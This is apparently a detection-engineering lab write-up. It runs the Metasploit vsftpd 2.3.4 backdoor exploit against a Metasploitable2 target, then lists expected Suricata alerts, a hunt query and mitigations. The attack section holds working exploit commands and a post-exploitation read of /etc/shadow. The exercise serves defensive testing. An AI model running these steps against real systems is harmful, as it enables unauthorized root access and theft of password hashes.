# Metasploit: vsftpd 2.3.4 backdoor on Metasploitable2

| | |
|---|---|
| **Tactic** | Initial Access → Execution |
| **Technique** | T1190, T1059.004 Unix Shell |
| **Attacker** | Parrot OS (10.10.10.5) |

> ⚠️ Lab only. Run this exclusively against the isolated lab network described in [01-architecture](../docs/01-architecture.md).

## Objective
Exploit a known backdoored service, get a root shell, and test whether the SIEM can see it without an agent on the target.

## Attack
```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.10.10.30
run
# in the shell
id; uname -a; cat /etc/shadow | head -3
```

## Expected detection
| Source | Rule | Expected |
|---|---|---|
| Suricata | 86601 | ET signature for the vsftpd backdoor (smiley `:)` username) |
| Suricata | 86601 | Possible shell traffic on 6200/tcp |
| Metasploitable2 syslog | - | Very little. This is the lesson: **no agent = limited visibility** |

## Hunt
```
data.dest_ip:10.10.10.30 and rule.groups:suricata
```

## Mitigation
- Patch and decommission legacy services; this backdoor was patched in 2011.
- Network detection matters most for unmanaged and legacy assets.
- Asset inventory: you can't protect what you don't know is there.

## My results  <!-- fill in after running the exercise -->

- **Date run:**
- **Detected?** ☐ Yes ☐ Partially ☐ No
- **Rule IDs that fired:**
- **Time from attack to alert:**
- **Screenshots:** `evidence/04-vsftpd-backdoor/` (attack terminal, Wazuh alert, alert JSON)
- **What I learned / what I'd tune:**
